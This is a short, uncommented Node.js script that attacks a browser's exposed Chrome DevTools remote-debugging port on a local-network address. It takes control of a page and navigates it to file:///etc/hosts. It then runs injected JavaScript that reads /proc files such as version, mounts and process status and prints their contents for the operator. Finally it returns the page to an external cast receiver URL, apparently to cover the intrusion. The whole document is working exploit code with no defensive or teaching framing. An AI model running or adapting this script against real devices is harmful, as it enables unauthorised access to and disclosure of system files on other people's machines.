#!/usr/bin/env node
const host='192.168.9.96', port='9222';
const targets=await (await fetch(`http://${host}:${port}/json`)).json();
const page=targets.find(t=>t.type==='page')||targets[0];
const ws=new WebSocket(page.webSocketDebuggerUrl); let id=0; const pending=new Map();
function send(m,p={}){return new Promise((res,rej)=>{const mid=++id;pending.set(mid,{res,rej});ws.send(JSON.stringify({id:mid,method:m,params:p}));});}
ws.addEventListener('message',ev=>{const m=JSON.parse(typeof ev.data==='string'?ev.data:ev.data.toString());if(m.id&&pending.has(m.id)){const p=pending.get(m.id);pending.delete(m.id);m.error?p.rej(new Error(JSON.stringify(m.error))):p.res(m.result);}});
await new Promise((res,rej)=>{ws.addEventListener('open',res);ws.addEventListener('error',rej);setTimeout(()=>rej(new Error('open timeout')),8000);});
try{
  await send('Page.navigate',{url:'file:///etc/hosts'}); await new Promise(r=>setTimeout(r,1200));
  const expr=`(async()=>{ const out={}; for (const u of ['file:///proc/version','file:///proc/fts','file:///proc/1/status','file:///proc/mounts','file:///proc/self/status']) { try { const r=await fetch(u); out[u]={status:r.status,text:(await r.text()).slice(0,1000)}; } catch(e){ out[u]={err:String(e)}; } } return JSON.stringify(out); })()`;
  const r=await send('Runtime.evaluate',{expression:expr,returnByValue:true,awaitPromise:true});
  console.log(r.result && r.result.value);
  await send('Page.navigate',{url:'https://cast.001060.xyz/receiver.html'}); await new Promise(r=>setTimeout(r,1000));
}catch(e){console.error('ERR',e.message);}
ws.close(); process.exit(0);
